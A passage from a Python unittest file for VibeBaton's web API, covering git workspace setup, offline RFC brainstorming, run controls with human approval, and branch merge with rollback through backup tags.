        self.global_config.write_text("[user]\n\tname = Ada\n\temail = ada@example.invalid\n", encoding="utf-8")
        self._select()
        status, body = self._post("/api/workspace/init-git")
        self.assertEqual(status, 200, body)
        self.assertIs(body["has_commits"], True)
        self.assertEqual((self._local("user.name"), self._local("user.email")), (None, None))
        self.assertEqual(_git(self.target, "log", "-1", "--format=%an <%ae>"), "Ada <ada@example.invalid>")

    def test_repo_without_commits_is_repaired_in_place(self) -> None:
        subprocess.run(["git", "init", "-q", "-b", "main", str(self.target)], check=True, capture_output=True)
        _git(self.target, "add", "notes.txt")
        self._select()
        self.assertIs(self._get("/api/workspace/info")[1]["has_commits"], False)
        status, body = self._post("/api/workspace/init-git")
        self.assertEqual(status, 200, body)
        self.assertEqual((body["created"], body["has_commits"], body["branch"]), (False, True, "main"))
        self.assertEqual(self._local("user.name"), "VibeBaton")
        self.assertEqual(_git(self.target, "ls-tree", "-r", "HEAD"), "")
        self.assertEqual(_git(self.target, "diff", "--cached", "--name-only"), "notes.txt")
        # Idempotent once a commit exists.
        before = _git(self.target, "rev-parse", "HEAD")
        self.assertEqual(self._post("/api/workspace/init-git")[1]["created"], False)
        self.assertEqual(_git(self.target, "rev-parse", "HEAD"), before)

    def test_failed_first_commit_is_reported_not_swallowed(self) -> None:
        subprocess.run(["git", "init", "-q", "-b", "main", str(self.target)], check=True, capture_output=True)
        hook = self.target / ".git" / "hooks" / "pre-commit"
        hook.write_text("#!/bin/sh\necho blocked by hook >&2\nexit 1\n", encoding="utf-8", newline="\n")
        hook.chmod(0o755)
        self._select()
        status, body = self._post("/api/workspace/init-git")
        self.assert_error((status, body), 500)
        self.assertIn("blocked by hook", body["error"])
        self.assertIs(self._get("/api/workspace/info")[1]["has_commits"], False)

    def test_run_start_refuses_a_repo_without_commits(self) -> None:
        subprocess.run(["git", "init", "-q", "-b", "main", str(self.target)], check=True, capture_output=True)
        self._select()
        with all_ready_host():
            status, body = self._post("/api/runs/start", {"rfc_markdown": "# RFC\n\nHello.\n"})
        self.assert_error((status, body), 400)
        self.assertIn("commit", body["error"])
        self.assertEqual(self.spawn_calls, [])


class TestBrainstormApi(GuidedApiTestCase):
    MESSAGES = [{"role": "user", "content": "Add a /health endpoint that reports the app version."}]

    def test_offline_chat_returns_blueprint_without_writing_rfc(self) -> None:
        payload = {"messages": self.MESSAGES, "scenario": "new_feature", "offline": True}
        status, body = self._post("/api/brainstorm/chat", payload)
        self.assertEqual(status, 200, body)
        self.assertEqual(set(body), TURN_FIELDS | {"session_revision"})
        self.assertIsNone(body["error"])
        self.assertEqual([item["id"] for item in body["guide"]["checklist"]], list(CHECKLIST_IDS))
        self.assertIs(body["offline"], True)
        self.assertIsNone(body["provider_used"])
        self.assertTrue(body["reply"].strip())
        self.assertTrue(body["rfc_markdown"].startswith("# "))
        blueprint = body["blueprint"]
        self.assertEqual(set(blueprint), BLUEPRINT_FIELDS)
        for field in ("deliverables", "touched_areas", "verification_plan"):
            self.assertIsInstance(blueprint[field], list)
            self.assertTrue(all(isinstance(item, str) for item in blueprint[field]))
        self.assertIsInstance(blueprint["readiness_score"], int)
        self.assertTrue(0 <= blueprint["readiness_score"] <= 100)
        self.assertIsInstance(blueprint["ready_to_launch"], bool)
        self.assertIsNone(CONDESCENDING.search(json.dumps(body, ensure_ascii=False)))
        self.assertFalse((self.repo / ".baton" / "00_RFC.md").exists())
        # Deterministic offline composer: same input, same output (except monotonic session_revision).
        self.assertEqual(
            self._post("/api/brainstorm/chat", payload),
            (200, {**body, "session_revision": body["session_revision"] + 1}),
        )

    def test_chat_forwards_the_lineup_l0_model_choice(self) -> None:
        overrides = {"brainstorm_and_final_gate": "codex_sub:gpt-6.2-astra@xhigh"}
        with unittest.mock.patch("vibebaton.web_server.brainstorm_turn", return_value={"reply": "ok"}) as turn:
            status, _ = self._post("/api/brainstorm/chat", {"messages": self.MESSAGES, "model_overrides": overrides})
            self.assertEqual(status, 200)
            self.assertEqual(turn.call_args.kwargs["model_overrides"], overrides)
            status, _ = self._post("/api/brainstorm/chat", {"messages": self.MESSAGES})
            self.assertEqual(status, 200)
            self.assertIsNone(turn.call_args.kwargs["model_overrides"])
        status, _ = self._post("/api/brainstorm/chat", {"messages": self.MESSAGES, "model_overrides": {"x": 3}})
        self.assertEqual(status, 400)

    def test_multi_turn_chat_accepts_history(self) -> None:
        messages = [
            *self.MESSAGES,
            {"role": "assistant", "content": "Which framework serves the app?"},
            {"role": "user", "content": "The stdlib http.server; verify with python -m unittest."},
        ]
        with fake_cli_env(installed={"node", "codex"}, authenticated={"codex"}):
            status, body = self._post("/api/brainstorm/chat", {"messages": messages, "offline": True})
        self.assertEqual(status, 200, body)
        self.assertTrue(body["rfc_markdown"].startswith("# "))
        self.assertIs(body["blueprint"]["ready_to_launch"], True)
        self.assertIn("recommendation", body)

    def test_offline_chat_supports_chinese_locale_and_zh_input(self) -> None:
        status, body = self._post(
            "/api/brainstorm/chat",
            {"messages": [{"role": "user", "content": "新增一个健康检查接口"}], "scenario": "new_feature", "offline": True, "locale": "zh"},
        )
        self.assertEqual(status, 200, body)
        self.assertIn("蓝图", body["reply"])
        self.assertIn("交付一个新功能", body["reply"])

    def test_offline_chat_handles_punctuation_only_cjk_turn(self) -> None:
        status, body = self._post(
            "/api/brainstorm/chat",
            {"messages": [{"role": "user", "content": "？？？"}], "offline": True, "locale": "zh"},
        )
        self.assertEqual(status, 200, body)
        self.assertTrue(body["rfc_markdown"].startswith("# "))

    def test_chat_rejects_bad_payloads(self) -> None:
        for payload in (
            {},
            {"messages": []},
            {"messages": "hello"},
            {"messages": [{"role": "system", "content": "x"}]},
            {"messages": [{"role": "user", "content": 3}]},
            {"messages": [{"role": "assistant", "content": "last turn must be the user"}]},
            {"messages": self.MESSAGES, "scenario": "not-a-scenario", "offline": True},
        ):
            with self.subTest(payload=payload):
                self.assert_error(self._post("/api/brainstorm/chat", payload), 400)

    def test_confirm_writes_rfc_and_scores_it(self) -> None:
        rfc = (
            "# Health endpoint\n\n## Goals\n\n- Add GET /health.\n\n## Constraints\n\n- Stdlib only.\n\n"
            "## Verification & Acceptance Criteria\n\n```bash\npython -m unittest discover -s tests\n```\n"
        )
        status, body = self._post("/api/brainstorm/confirm", {"rfc_markdown": rfc})
        self.assertEqual(status, 200, body)
        self.assertEqual(set(body), {"rfc_path", "readiness", "ready_to_launch"})
        rfc_path = self.repo / ".baton" / "00_RFC.md"
        self.assertEqual(Path(body["rfc_path"]), rfc_path)
        self.assertEqual(rfc_path.read_text(encoding="utf-8"), rfc)
        self.assertEqual(
            set(body["readiness"]), {"score", "safe_for_overnight", "missing_sections", "warnings", "detected_commands"}
        )
        self.assertEqual(body["ready_to_launch"], body["readiness"]["safe_for_overnight"])
        self.assertIs(self._get("/api/workspace/info")[1]["has_rfc"], True)

    def test_confirm_rejects_blank_markdown(self) -> None:
        for payload in ({}, {"rfc_markdown": "   "}, {"rfc_markdown": 1}):
            with self.subTest(payload=payload):
                self.assert_error(self._post("/api/brainstorm/confirm", payload), 400)
        self.assertFalse((self.repo / ".baton" / "00_RFC.md").exists())


class TestRunGuidedApi(GuidedApiTestCase):
    def test_shared_database_history_and_controls_belong_to_the_selected_workspace(self) -> None:
        own = self.seed_run()
        other = Path(self.enterContext(tempfile.TemporaryDirectory())).resolve()
        document = other / "other.md"
        document.write_text("# Other project\n", encoding="utf-8")
        foreign = self.store.create_run(other, document)
        self.assertEqual([row["id"] for row in self._get("/api/runs")[1]["runs"]], [own])
        self.assertEqual(self._get("/api/runs/latest")[1]["run"]["id"], own)
        for url in (f"/api/runs/{foreign}", f"/api/runs/{foreign}/rfc", f"/api/runs/{foreign}/case-export"):
            self.assertEqual(self._get(url)[0], 404)
        self.assertEqual(self._post(f"/api/runs/{foreign}/control", {"action": "pause"})[0], 404)
        self.assertEqual(self.store.get_run(foreign)["status"], "PENDING")
    def test_pause_cannot_reopen_a_terminal_run(self) -> None:
        for status in (RunStatus.COMPLETED, RunStatus.FAILED):
            run_id = self.seed_run(status)
            response = self._post(f"/api/runs/{run_id}/control", {"action": "pause"})
            self.assert_error(response, 409)
            self.assertEqual(self.store.get_run(run_id)["status"], status.value)

    def test_resume_and_approval_keep_the_workspace_reserved_until_spawn(self) -> None:
        reserved = []

        def spawn(repo, config, run_id):
            lock = self.server._launch_lock
            acquired = lock.acquire(blocking=False)
            if acquired:
                lock.release()
            reserved.append(not acquired)
            return self.fake_spawner(repo, config, run_id)

        self.server.daemon_spawner = spawn
        for status, route, payload in (
            (RunStatus.PAUSED, "control", {"action": "resume"}),
            (RunStatus.WAITING_HUMAN, "resolve", {"decision": "approve"}),
        ):
            run_id = self.seed_run(status)
            self.assertEqual(self._post(f"/api/runs/{run_id}/{route}", payload)[0], 200)
        self.assertEqual(reserved, [True, True])

    def test_task_test_status_follows_its_command_receipt(self) -> None:
        run_id = self.seed_run(verify_cmd="python -V")
        task = "M1-T1"
        url = f"/api/runs/{run_id}/tasks/{task}"
        self.store.log_event(run_id, "task_passed", task_id=task)
        self.assertEqual(self._get(url)[1]["test_status"], "not_run")
        for code, expected in ((1, "failed"), (0, "passed")):
            self.store.log_event(run_id, "gate_receipt", task_id=task,
                                 payload={"scope": "task", "target_id": task, "command": "python -V", "exit_code": code})
            self.store.log_event(run_id, "task_review_passed", task_id=task)
            self.assertEqual(self._get(url)[1]["test_status"], expected)
        self.store.update_task(run_id, task, status=TaskStatus.FAILED, last_error=" \n")
        for lang in ("en", "zh"):
            self.assertEqual(self._get(f"{url}?lang={lang}")[0], 200)

    def test_task_detail(self) -> None:
        run_id = self.seed_run()
        self.store.update_task(run_id, "M1-T1", status=TaskStatus.PASSED, duration_sec=12.5)
        status, body = self._get(f"/api/runs/{run_id}/tasks/M1-T1")
        self.assertEqual(status, 200, body)
        self.assertEqual(set(body), TASK_DETAIL_FIELDS)
        self.assertEqual((body["run_id"], body["task_id"], body["milestone_id"]), (run_id, "M1-T1", "M1"))
        self.assertEqual((body["title"], body["status"]), ("Write the greeting", "PASSED"))
        self.assertEqual(body["elapsed_sec"], 12.5)
        self.assertEqual((body["tier"], body["attempts"], body["test_status"]), ("routine", 0, "not_configured"))
        self.assertIn("Write the greeting", body["summary"])
        self.assertIn("passed", body["summary"])
        self.assertIsInstance(body["cost_usd"], float)
        self.assertIsInstance(body["changed_files"], list)
        for field in ("provider", "model", "review_verdict"):
            self.assertIsInstance(body[field], (str, type(None)), field)

        status_zh, body_zh = self._get(f"/api/runs/{run_id}/tasks/M1-T1?lang=zh")
        self.assertEqual(status_zh, 200, body_zh)
        self.assertEqual(set(body_zh), TASK_DETAIL_FIELDS)
        self.assertIn("Write the greeting", body_zh["summary"])
        self.assertIn("已完成", body_zh["summary"])

    def test_task_detail_reports_changed_files_from_engine_events(self) -> None:
        run_id = self.seed_run()
        # Same shape the engine logs after the path-whitelist check; the latest attempt wins.
        for attempt, files in ((1, ["src/old.py"]), (2, ["src/hello.py", "tests/test_hello.py"])):
            self.store.log_event(
                run_id, "task_changes", task_id="M1-T1", milestone_id="M1",
                message=f"attempt {attempt}", payload={"changed_files": files},
            )
        status, body = self._get(f"/api/runs/{run_id}/tasks/M1-T1")
        self.assertEqual(status, 200, body)
        self.assertEqual(body["changed_files"], ["src/hello.py", "tests/test_hello.py"])

    def test_task_detail_not_found(self) -> None:
        run_id = self.seed_run()
        self.assert_error(self.get(f"/api/runs/{run_id}/tasks/M9-T9")[::2], 404)
        self.assert_error(self.get("/api/runs/run-missing/tasks/M1-T1")[::2], 404)

    def test_resolve_approve_resumes_daemon(self) -> None:
        run_id = self.seed_run(RunStatus.WAITING_HUMAN)
        status, body = self._post(f"/api/runs/{run_id}/resolve", {"decision": "approve", "note": "Looks right"})
        self.assertEqual(status, 200, body)
        self.assertEqual(body, {"run_id": run_id, "decision": "approve", "daemon_pid": 4242})
        self.assertEqual(self.spawn_calls, [(self.repo, self.config_path, run_id)])
        self.assertEqual(self.store.get_run(run_id)["status"], "RUNNING")

    def test_resolve_reject_pauses_without_daemon(self) -> None:
        run_id = self.seed_run(RunStatus.WAITING_HUMAN)
        status, body = self._post(f"/api/runs/{run_id}/resolve", {"decision": "reject"})
        self.assertEqual(status, 200, body)
        self.assertEqual(body, {"run_id": run_id, "decision": "reject", "daemon_pid": None})
        self.assertEqual(self.spawn_calls, [])
        self.assertEqual(self.store.get_run(run_id)["status"], "PAUSED")

    def test_resolve_errors(self) -> None:
        waiting = self.seed_run(RunStatus.WAITING_HUMAN)
        self.assert_error(self._post(f"/api/runs/{waiting}/resolve", {"decision": "maybe"}), 400)
        self.assert_error(self._post("/api/runs/run-missing/resolve", {"decision": "approve"}), 404)
        self.assertEqual(self.spawn_calls, [])

    def test_guided_resolve_round_trip(self) -> None:
        run_id = self.seed_run(RunStatus.WAITING_HUMAN)
        self.store.update_task(run_id, "M1-T1", status=TaskStatus.WAITING_HUMAN)
        payload = {"task_id": "M1-T1", "choice": "approve", "note": "Keep the friendly tone"}
        status, body = self._post(f"/api/runs/{run_id}/resolve", payload)
        self.assertEqual(status, 200, body)
        self.assertEqual(body, {"ok": True, "run_id": run_id, "task_id": "M1-T1", "status": "RUNNING"})
        self.assertEqual(self.spawn_calls, [(self.repo, self.config_path, run_id)])
        recorded = json.loads(self.store.get_run(run_id)["human_decision"])
        self.assertEqual(
            (recorded["decision"], recorded["note"], recorded["task_id"]), ("approve", "Keep the friendly tone", "M1-T1")
        )
        events = self.store.get_events(run_id, task_id="M1-T1", limit=-1)
        self.assertIn("human_decision", [event["kind"] for event in events])

        status, body = self._post(f"/api/runs/{run_id}/resolve", {"task_id": "M1-T1", "choice": "reject"})
        self.assertEqual(status, 200, body)
        self.assertEqual(body, {"ok": True, "run_id": run_id, "task_id": "M1-T1", "status": "PAUSED"})
        self.assertEqual(len(self.spawn_calls), 1)

    def test_guided_resolve_errors(self) -> None:
        run_id = self.seed_run(RunStatus.WAITING_HUMAN)
        path = f"/api/runs/{run_id}/resolve"
        self.assert_error(self._post(path, {"task_id": "M1-T1", "choice": "maybe"}), 400)
        self.assert_error(self._post(path, {"choice": "approve"}), 400)
        self.assert_error(self._post(path, {"task_id": "M1-T1", "choice": "approve", "note": 3}), 400)
        self.assert_error(self._post(path, {"task_id": "M9-T9", "choice": "approve"}), 404)
        self.assertEqual(self.spawn_calls, [])
        self.assertEqual(self.store.get_run(run_id)["status"], "WAITING_HUMAN")

    def _prepare_dev_branch(self) -> tuple[str, str]:
        base_head = _git(self.repo, "rev-parse", "main")
        _git(self.repo, "checkout", "-q", "-b", "dev")
        (self.repo / "feature.txt").write_text("from the relay\n", encoding="utf-8")
        _git(self.repo, "add", "feature.txt")
        _git(self.repo, "commit", "-q", "-m", "feature")
        dev_head = _git(self.repo, "rev-parse", "dev")
        _git(self.repo, "checkout", "-q", "main")
        return base_head, dev_head

    def test_finalize_approve_tags_backup_then_merges_dev(self) -> None:
        run_id = self.seed_run(RunStatus.READY_FOR_FINAL_GATE)
        base_head, dev_head = self._prepare_dev_branch()
        status, body = self._post(f"/api/runs/{run_id}/finalize", {"action": "approve"})
        self.assertEqual(status, 200, body)
        self.assertEqual(set(body), FINALIZE_FIELDS | {"merged_commit", "changed_files"})
        tag = f"baton-backup/{run_id}"
        self.assertEqual(
            (body["ok"], body["action"], body["status"], body["backup_tag"]), (True, "approve", "COMPLETED", tag)
        )
        self.assertEqual(body["base_branch"], "main")
        self.assertEqual(_git(self.repo, "tag", "--list", tag), tag)
        self.assertEqual(_git(self.repo, "rev-parse", f"{tag}^{{commit}}"), base_head)
        self.assertEqual(body["base_head"], _git(self.repo, "rev-parse", "main"))
        self.assertEqual(body["merged_commit"], body["base_head"])
        self.assertEqual(body["changed_files"], ["feature.txt"])
        # merge_branch_into squash-merges: main gains one commit carrying the dev branch's content.
        self.assertEqual(_git(self.repo, "rev-parse", "main^"), base_head)
        self.assertEqual(_git(self.repo, "diff", dev_head, "main"), "")
        self.assertEqual(_git(self.repo, "symbolic-ref", "--short", "HEAD"), "main")
        self.assertEqual((self.repo / "feature.txt").read_text(encoding="utf-8"), "from the relay\n")
        self.assertEqual(self.store.get_run(run_id)["status"], "COMPLETED")

    def test_finalize_approve_keeps_tag_created_at_run_start(self) -> None:
        run_id = self.seed_run(RunStatus.READY_FOR_FINAL_GATE)
        base_head = _git(self.repo, "rev-parse", "main")
        self.assertEqual(create_backup_tag(self.repo, run_id, "main"), f"baton-backup/{run_id}")
        (self.repo / "later.txt").write_text("landed after the run started\n", encoding="utf-8")
        _git(self.repo, "add", "later.txt")
        _git(self.repo, "commit", "-q", "-m", "later")
        _git(self.repo, "branch", "dev")
        status, body = self._post(f"/api/runs/{run_id}/finalize", {"action": "approve"})
        self.assertEqual(status, 200, body)
        self.assertEqual(_git(self.repo, "rev-parse", f"baton-backup/{run_id}^{{commit}}"), base_head)
        # changed_files covers only the run's merge, not commits that landed on main during the run.
        self.assertEqual(body["changed_files"], [])

    def test_finalize_approve_requires_final_gate_and_clean_tree(self) -> None:
        running = self.seed_run(RunStatus.RUNNING)
        self.assert_error(self._post(f"/api/runs/{running}/finalize", {"action": "approve"}), 409)
        run_id = self.seed_run(RunStatus.READY_FOR_FINAL_GATE)
        self._prepare_dev_branch()
        (self.repo / "README.md").write_text("local edit\n", encoding="utf-8")
        self.assert_error(self._post(f"/api/runs/{run_id}/finalize", {"action": "approve"}), 409)
        self.assertEqual(_git(self.repo, "tag", "--list", "baton-backup/*"), "")
        self.assertEqual(self.store.get_run(run_id)["status"], "READY_FOR_FINAL_GATE")

    def test_approval_keeps_an_ignored_local_file_that_the_result_would_replace(self) -> None:
        run_id = self.seed_run(RunStatus.READY_FOR_FINAL_GATE)
        before = _git(self.repo, "rev-parse", "main")
        local = self.repo / "local-settings.txt"
        (self.repo / ".git/info/exclude").write_text("local-settings.txt\n", encoding="utf-8")
        _git(self.repo, "switch", "-c", "dev")
        local.write_text("repository defaults", encoding="utf-8")
        _git(self.repo, "add", "-f", local.name)
        _git(self.repo, "commit", "-qm", "deliver defaults")
        _git(self.repo, "switch", "main")
        local.write_text("personal draft", encoding="utf-8")
        status, _ = self._post(f"/api/runs/{run_id}/finalize", {"action": "approve"})
        self.assertEqual(status, 409)
        self.assertEqual(local.read_text(encoding="utf-8"), "personal draft")
        self.assertEqual(_git(self.repo, "rev-parse", "main"), before)
        self.assertEqual(_git(self.repo, "symbolic-ref", "HEAD"), "refs/heads/main")

    def test_legacy_approval_with_same_named_tag_uses_the_checked_out_branch(self) -> None:
        run_id = self.seed_run(RunStatus.READY_FOR_FINAL_GATE)
        initial, _ = self._prepare_dev_branch()
        _git(self.repo, "tag", "main", initial)
        status, body = self._post(f"/api/runs/{run_id}/finalize", {"action": "approve"})
        self.assertEqual(status, 200, body)
        self.assertEqual(_git(self.repo, "rev-parse", "refs/tags/main"), initial)
        self.assertNotEqual(body["merged_commit"], initial)

    def test_finalize_rollback_restores_backup(self) -> None:
        run_id = self.seed_run(RunStatus.READY_FOR_FINAL_GATE)
        base_head, _ = self._prepare_dev_branch()
        self.assertEqual(self._post(f"/api/runs/{run_id}/finalize", {"action": "approve"})[0], 200)
        status, body = self._post(f"/api/runs/{run_id}/finalize", {"action": "rollback"})
        self.assertEqual(status, 200, body)
        self.assertEqual((body["action"], body["status"]), ("rollback", "PAUSED"))
        self.assertEqual(body["backup_tag"], f"baton-backup/{run_id}")
        self.assertEqual(body["base_head"], base_head)
        self.assertEqual(body["restored_to"], base_head)
        self.assertEqual(_git(self.repo, "rev-parse", "main"), base_head)
        self.assertFalse((self.repo / "feature.txt").exists())

    def test_finalize_rollback_keeps_base_commits_made_during_run(self) -> None:
        run_id = self.seed_run(RunStatus.READY_FOR_FINAL_GATE)
        run_start = _git(self.repo, "rev-parse", "main")
        create_backup_tag(self.repo, run_id, "main")  # the engine tags the base at run start
        self._prepare_dev_branch()
        (self.repo / "interim.txt").write_text("user work during the run\n", encoding="utf-8")
        _git(self.repo, "add", "interim.txt")
        _git(self.repo, "commit", "-q", "-m", "interim")
        interim = _git(self.repo, "rev-parse", "main")
        status, body = self._post(f"/api/runs/{run_id}/finalize", {"action": "approve"})
        self.assertEqual(status, 200, body)
        self.assertEqual(body["changed_files"], ["feature.txt"])
        self.assertEqual(_git(self.repo, "rev-parse", "main^"), interim)
        status, body = self._post(f"/api/runs/{run_id}/finalize", {"action": "rollback"})
        self.assertEqual(status, 200, body)
        self.assertEqual((body["restored_to"], body["base_head"]), (interim, interim))
        self.assertEqual(_git(self.repo, "rev-parse", "main"), interim)
        self.assertNotEqual(interim, run_start)
        self.assertTrue((self.repo / "interim.txt").exists())
        self.assertFalse((self.repo / "feature.txt").exists())
        self.assertEqual(self.store.get_run(run_id)["status"], "PAUSED")

    def test_rollback_uses_the_branch_recorded_at_approval(self) -> None:
        run_id = self.seed_run(RunStatus.READY_FOR_FINAL_GATE)
        initial, _ = self._prepare_dev_branch()
        status, body = self._post(f"/api/runs/{run_id}/finalize", {"action": "approve"})
        self.assertEqual(status, 200, body)
        merged = body["merged_commit"]
        _git(self.repo, "branch", "release", merged)
        text = self.config_path.read_text(encoding="utf-8")
        self.config_path.write_text(text.replace('base_branch = "main"', 'base_branch = "release"'), encoding="utf-8")
        status, body = self._post(f"/api/runs/{run_id}/finalize", {"action": "rollback"})
        self.assertEqual(status, 200, body)
        self.assertEqual(_git(self.repo, "rev-parse", "release"), merged)
        self.assertEqual(_git(self.repo, "rev-parse", "main"), initial)
        self.assertEqual(body["base_branch"], "main")

    def test_finalize_rollback_of_noop_merge_leaves_base_untouched(self) -> None:
        run_id = self.seed_run(RunStatus.READY_FOR_FINAL_GATE)
        create_backup_tag(self.repo, run_id, "main")
        (self.repo / "later.txt").write_text("landed after the run started\n", encoding="utf-8")
        _git(self.repo, "add", "later.txt")
        _git(self.repo, "commit", "-q", "-m", "later")
        _git(self.repo, "branch", "dev")  # dev has nothing beyond main: the squash merge is empty
        head = _git(self.repo, "rev-parse", "main")
        status, body = self._post(f"/api/runs/{run_id}/finalize", {"action": "approve"})
        self.assertEqual(status, 200, body)
        self.assertEqual(body["merged_commit"], head)
        status, body = self._post(f"/api/runs/{run_id}/finalize", {"action": "rollback"})
        self.assertEqual(status, 200, body)
        self.assertEqual((body["restored_to"], body["base_head"]), (head, head))
        self.assertEqual(_git(self.repo, "rev-parse", "main"), head)
        self.assertTrue((self.repo / "later.txt").exists())

    def test_finalize_rollback_refuses_approval_without_pre_merge_head(self) -> None:
        run_id = self.seed_run(RunStatus.COMPLETED)
        create_backup_tag(self.repo, run_id, "main")
        head = _git(self.repo, "rev-parse", "main")
        self.store.log_event(run_id, "final_gate_approved", actor="human", message="",
                             payload={"backup_tag": f"baton-backup/{run_id}", "merged_commit": head})
        self.assert_error(self._post(f"/api/runs/{run_id}/finalize", {"action": "rollback"}), 409)
        self.assertEqual(_git(self.repo, "rev-parse", "main"), head)
        self.assertEqual(self.store.get_run(run_id)["status"], "COMPLETED")

    def test_finalize_rollback_requires_approved_run(self) -> None:
        for status in (RunStatus.READY_FOR_FINAL_GATE, RunStatus.RUNNING, RunStatus.PAUSED):
            run_id = self.seed_run(status)
            create_backup_tag(self.repo, run_id, "main")
            head = _git(self.repo, "rev-parse", "main")
            self.assert_error(self._post(f"/api/runs/{run_id}/finalize", {"action": "rollback"}), 409)
            self.assertEqual(_git(self.repo, "rev-parse", "main"), head)
            self.assertEqual(self.store.get_run(run_id)["status"], status.value)
        # COMPLETED by the engine without a recorded final-gate approval is refused too.
        run_id = self.seed_run(RunStatus.COMPLETED)
        create_backup_tag(self.repo, run_id, "main")
        self.assert_error(self._post(f"/api/runs/{run_id}/finalize", {"action": "rollback"}), 409)

    def test_finalize_rollback_refuses_when_base_moved_past_merge(self) -> None:
        run_id = self.seed_run(RunStatus.READY_FOR_FINAL_GATE)
        self._prepare_dev_branch()
        self.assertEqual(self._post(f"/api/runs/{run_id}/finalize", {"action": "approve"})[0], 200)
        (self.repo / "user.txt").write_text("user work after the merge\n", encoding="utf-8")
        _git(self.repo, "add", "user.txt")
        _git(self.repo, "commit", "-q", "-m", "user work")
        moved_head = _git(self.repo, "rev-parse", "main")
        self.assert_error(self._post(f"/api/runs/{run_id}/finalize", {"action": "rollback"}), 409)
        self.assertEqual(_git(self.repo, "rev-parse", "main"), moved_head)
        self.assertTrue((self.repo / "user.txt").exists())
        self.assertEqual(self.store.get_run(run_id)["status"], "COMPLETED")

    def test_finalize_rollback_only_once(self) -> None:
        run_id = self.seed_run(RunStatus.READY_FOR_FINAL_GATE)
        self._prepare_dev_branch()
        self.assertEqual(self._post(f"/api/runs/{run_id}/finalize", {"action": "approve"})[0], 200)
        self.assertEqual(self._post(f"/api/runs/{run_id}/finalize", {"action": "rollback"})[0], 200)
        self.assert_error(self._post(f"/api/runs/{run_id}/finalize", {"action": "rollback"}), 409)

    def test_finalize_revise_records_note_without_git_changes(self) -> None:
        run_id = self.seed_run(RunStatus.READY_FOR_FINAL_GATE)
        base_head, _ = self._prepare_dev_branch()
        status, body = self._post(f"/api/runs/{run_id}/finalize", {"action": "revise", "note": "Rename the file"})
        self.assertEqual(status, 200, body)
        self.assertEqual((body["action"], body["status"], body["backup_tag"]), ("revise", "PAUSED", None))
        revisions = self.repo / ".baton" / "runs" / run_id / "revisions.md"
        self.assertEqual(Path(body["revisions_path"]), revisions)
        self.assertIn("Rename the file", revisions.read_text(encoding="utf-8"))
        self.assertEqual(json.loads(self.store.get_run(run_id)["human_decision"])["note"], "Rename the file")
        self.assertEqual(_git(self.repo, "rev-parse", "main"), base_head)
        self.assertEqual(_git(self.repo, "tag", "--list", "baton-backup/*"), "")

    def test_finalize_errors(self) -> None:
        run_id = self.seed_run(RunStatus.READY_FOR_FINAL_GATE)
        self.assert_error(self._post(f"/api/runs/{run_id}/finalize", {"action": "ship-it"}), 400)
        self.assert_error(self._post(f"/api/runs/{run_id}/finalize", {"action": "revise"}), 400)
        self.assert_error(self._post("/api/runs/run-missing/finalize", {"action": "approve"}), 404)
        self.assert_error(self._post(f"/api/runs/{run_id}/finalize", {"action": "rollback"}), 409)

        done_run = self.seed_run(RunStatus.COMPLETED)
        self.assert_error(self._post(f"/api/runs/{done_run}/finalize", {"action": "revise", "note": "Too late"}), 409)


class TestBackupTags(unittest.TestCase):
    def setUp(self) -> None:
        self.enterContext(unittest.mock.patch.dict(os.environ, GIT_IDENTITY))
        self.repo = Path(self.enterContext(tempfile.TemporaryDirectory())).resolve()
        _init_repo(self.repo)
        self.base = _git(self.repo, "rev-parse", "main")

    def _commit_on_dev(self) -> None:
        _git(self.repo, "checkout", "-q", "-b", "dev")
        (self.repo / "next.txt").write_text("next\n", encoding="utf-8")
        _git(self.repo, "add", "next.txt")
        _git(self.repo, "commit", "-q", "-m", "next")

    def test_create_is_lightweight_and_idempotent(self) -> None:
        tag = create_backup_tag(self.repo, "run-1", "main")
        self.assertEqual(tag, "baton-backup/run-1")
        self.assertEqual(_git(self.repo, "cat-file", "-t", tag), "commit")
        self._commit_on_dev()
        _git(self.repo, "checkout", "-q", "main")
        _git(self.repo, "merge", "-q", "dev")
        self.assertEqual(create_backup_tag(self.repo, "run-1", "main"), tag)
        self.assertEqual(_git(self.repo, "rev-parse", tag), self.base)

    def test_restore_resets_base_and_ignores_baton_state(self) -> None:
        (self.repo / ".gitignore").write_text("", encoding="utf-8")  # .baton/ shows up as untracked
        _git(self.repo, "commit", "-q", "-am", "stop ignoring .baton")
        self.base = _git(self.repo, "rev-parse", "main")
        create_backup_tag(self.repo, "run-1", "main")
        self._commit_on_dev()
        _git(self.repo, "checkout", "-q", "main")
        _git(self.repo, "merge", "-q", "dev")
        _git(self.repo, "checkout", "-q", "dev")
        (self.repo / ".baton").mkdir()
        (self.repo / ".baton" / "state.txt").write_text("kept\n", encoding="utf-8")
        self.assertEqual(restore_backup_tag(self.repo, "run-1", "main"), self.base)
        self.assertEqual(_git(self.repo, "symbolic-ref", "--short", "HEAD"), "main")
        self.assertEqual(_git(self.repo, "rev-parse", "main"), self.base)
        self.assertFalse((self.repo / "next.txt").exists())
        self.assertTrue((self.repo / ".baton" / "state.txt").exists())

    def test_restore_refuses_dirty_tree_and_missing_tag(self) -> None:
        with self.assertRaises(GitError):
            restore_backup_tag(self.repo, "run-missing", "main")
        create_backup_tag(self.repo, "run-1", "main")
        (self.repo / "scratch.txt").write_text("unsaved\n", encoding="utf-8")
        with self.assertRaisesRegex(GitError, "scratch.txt"):
            restore_backup_tag(self.repo, "run-1", "main")
        self.assertTrue((self.repo / "scratch.txt").exists())

    def test_backup_restore_keeps_an_ignored_local_copy(self) -> None:
        name = "local-settings.txt"
        path = self.repo / name
        (self.repo / ".git/info/exclude").write_text(name + "\n", encoding="utf-8")
        path.write_text("old defaults", encoding="utf-8")
        _git(self.repo, "add", "-f", name)
        _git(self.repo, "commit", "-qm", "old defaults")
        create_backup_tag(self.repo, "restore", "main")
        _git(self.repo, "rm", name)
        _git(self.repo, "commit", "-qm", "remove defaults")
        head = _git(self.repo, "rev-parse", "main")
        path.write_text("local draft", encoding="utf-8")
        with self.assertRaises(GitError):
            restore_backup_tag(self.repo, "restore", "main")
        self.assertEqual(path.read_text(encoding="utf-8"), "local draft")
        self.assertEqual(_git(self.repo, "rev-parse", "main"), head)

    def test_restore_preserves_user_edits_to_tracked_project_configuration(self) -> None:
        config = self.repo / ".baton" / "baton.toml"
        config.parent.mkdir(exist_ok=True)
        config.write_text("version = 1\n", encoding="utf-8")
        _git(self.repo, "add", "-f", ".baton/baton.toml")
        _git(self.repo, "commit", "-qm", "track project configuration")
        create_backup_tag(self.repo, "config", "main")
        self._commit_on_dev()
        config.write_text("version = 2\n", encoding="utf-8")
